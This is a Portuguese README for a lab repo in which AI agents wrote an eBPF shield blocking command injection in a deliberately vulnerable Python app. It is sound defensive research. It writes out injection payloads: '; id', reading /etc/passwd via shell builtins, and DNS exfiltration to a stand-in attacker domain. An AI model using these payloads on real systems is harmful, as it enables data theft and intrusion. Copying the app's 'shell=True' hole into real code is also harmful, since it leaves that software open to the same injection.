# shirudo-lab

Dei ao Codex uma app vulnerável e pedi-lhe um escudo eBPF para o Shirudo. Foram precisas
cinco voltas. A terceira carregou no kernel, assinada e verificada, e não bloqueava nada.

Este repo tem tudo: a app, o prompt, a versão do Codex, a versão final e o output de cada
volta. Corre num portátil Windows com 7 GB de RAM. Foi onde o fiz.

> A app em `target/` é vulnerável de propósito. Corre-a só dentro da VM de teste.

## o que é o Shirudo

A Cisco e a OpenAI publicaram-no em Novembro de 2026. Sai uma CVE, o patch ainda não chegou,
e tu carregas no kernel um programa eBPF que fecha o caminho do exploit. Eles chamam-lhe
upatch. Quando o patch chega, tiras.

Os upatches são assinados e medidos no TPM. Nem o root carrega um que não esteja assinado.
E a ideia é que seja um agente de IA a escrevê-los.

## o que aconteceu

A app é um servidor HTTP em Python. O `/lookup` passa o input para
`/bin/sh -c "getent hosts ..."`. Injecção de comandos de manual.

Há uma armadilha: a app precisa da shell e do `getent` para funcionar, por isso o escudo não
os pode simplesmente proibir. Foi de propósito.

1. Codex. O verificador recusou: um ponteiro que podia ser nulo.
2. Codex. Recusou outra vez: `file_permission` não pode ser sleepable.
3. Codex. Carregou. O `; id` correu na mesma. O escudo nunca reconhecia a app.
4. Claude. Corrigiu o reconhecimento e tirou regras que partiriam a app.
5. Claude. Os testes apanharam o DNS partido. Corrigido.

A 3 é a razão de este repo existir. Assinatura, verificador, TPM: tudo verde. E não fazia
nada. A assinatura diz quem fez o escudo. O verificador diz que ele não rebenta o kernel.
Nenhum dos dois diz se funciona.

Resultado final, a 7 de Dezembro de 2026, kernel `7.4-shirudo-ci-20261123`:

| teste | sem escudo | com escudo |
|---|---|---|
| uso normal (`/health`, `/lookup`, DNS) | ok | ok |
| `; id` | passou | bloqueado |
| escrever ficheiros com a shell | passou | bloqueado |
| ler dados com o `getent` | passou | passou |
| ler ficheiros com builtins da shell | passou | passou |

Latência igual: 0,37 ms no `/health`, com e sem escudo.

## o que o escudo não faz

O kernel não distingue o `sh -c` legítimo do injectado. É a mesma chamada. Com o escudo
ligado, ainda dá para:

- ler ficheiros com builtins: `while read l; do echo "$l"; done < /etc/passwd`
- ler dados com o `getent`: `getent passwd`
- tirar dados por DNS: `getent hosts segredo.atacante.com`

Não executa mais nada, não escreve ficheiros, não abre ligações. Serve para ganhar tempo.
A correcção a sério é tirar o `shell=True`.

## correr

Precisas de Linux com KVM e OpenSSL 3.5. No Windows, isso quer dizer WSL com Ubuntu 26.04.
O 24.04 não dá: traz o OpenSSL 3.0 e o Shirudo nem compila.

No PowerShell:

```powershell
wsl --install Ubuntu-26.04
```

No Ubuntu:

```sh
git clone https://github.com/Kingzincx/shirudo-lab ~/shirudo-lab
cd ~/shirudo-lab
sh setup/install.sh
```

Ele instala os pacotes e pára. Os grupos `kvm` e `docker` só contam depois de reentrares.
Corre `wsl --terminate Ubuntu-26.04` no PowerShell e depois:

```sh
cd ~/shirudo-lab && SKIP_APT=1 sh setup/install.sh
cd shirudo && TEST_VM_MEMORY=2G make -C testing vm VM_NAME=lab
```

O `2G` é por causa da minha RAM. A VM pede 4 GB por omissão.

Compilar o escudo e entrar na VM:

```sh
cd ~/shirudo-lab
sh scripts/host/build-upatch.sh
sh scripts/host/sync.sh
make -s -C shirudo/testing vm-ssh VM_NAME=lab
```

Já dentro da VM:

```sh
cd /workspace/shirudo/lab
sh scripts/vm/start_app.sh
python3 scripts/vm/verify.py antes
sh scripts/vm/demo-escudo.sh
python3 scripts/vm/verify.py depois
```

O `demo-escudo.sh` reinicia a app de propósito. O escudo só a reconhece quando ela abre a
porta 8080.

Para limpar, `sh scripts/vm/demo-limpar.sh` dentro da VM e `make -C testing vm-stop VM_NAME=lab`
fora. Remove sempre o escudo com o script: os upatches voltam a carregar no arranque.

## o Codex

O repo do Shirudo traz uma skill para agentes,
[`.agents/skills/upatch/SKILL.md`](https://github.com/shirudo-dev/shirudo/blob/main/.agents/skills/upatch/SKILL.md).
Abri a pasta do lab na app do Codex e colei [`prompts/codex.md`](prompts/codex.md). A primeira
versão levou-lhe 4 min 32 s.

Ele não podia compilar nem testar. Eu compilava, corria na VM e levava-lhe os erros. Estão em
[`results/voltas/`](results/voltas/). A versão 3 dele, tal como a entregou, está em
[`upatches/lab-sandbox/historico/`](upatches/lab-sandbox/historico/).

Acertou na estrutura: os hooks, a marca nos processos filhos, a lista de binários. Até
descreveu bem os próprios limites. Errou no que só aparece num kernel a sério.

## coisas que partiram

- `shirudo: image state: Permission denied`, mesmo como root. Dentro da VM usa
  `/run/shirudo/runtime/usr/bin/shirudo`. O do PATH não é o binário medido e é recusado.
- O que a VM escreve não aparece fora dela. A pasta partilhada é só de ida.
- Escudo carregado e nada bloqueado: arrancaste a app antes do escudo.
- Depois de reiniciar o PC, a VM some. Volta a correr o `make ... vm`.

## pastas

```
target/                a app vulnerável
upatches/lab-sandbox/  o escudo final, o README dele e a versão do Codex
prompts/               o prompt
results/               o output de cada volta e o final
scripts/host/          correm no Ubuntu
scripts/vm/            correm dentro da VM
setup/                 instalação
```

O código do Shirudo não está aqui. O `install.sh` clona-o para `shirudo/`.

## links

- Shirudo: [repo](https://github.com/shirudo-dev/shirudo), [docs](https://docs.shirudo.dev/),
  [quickstart](https://docs.shirudo.dev/start/quickstart.html),
  [requisitos](https://docs.shirudo.dev/operate/plan/system-requirements.html),
  [modelo de segurança](https://docs.shirudo.dev/security/security-model.html),
  [exemplos](https://docs.shirudo.dev/upatches/learn/examples.html)
- Lançamento: [The Register](https://www.theregister.com/a/5311795),
  [OODA Loop](https://oodaloop.com/briefs/technology/cisco-and-openai-launch-shirudo-an-open-source-linux-runtime-using-ai-generated-ebpf-shields-against-cyberattacks/),
  [matt.security](https://www.matt.security/blog/shirudo-explained)
- [BPF LSM no kernel](https://docs.kernel.org/bpf/prog_lsm.html)
- [Codex](https://github.com/openai/codex)
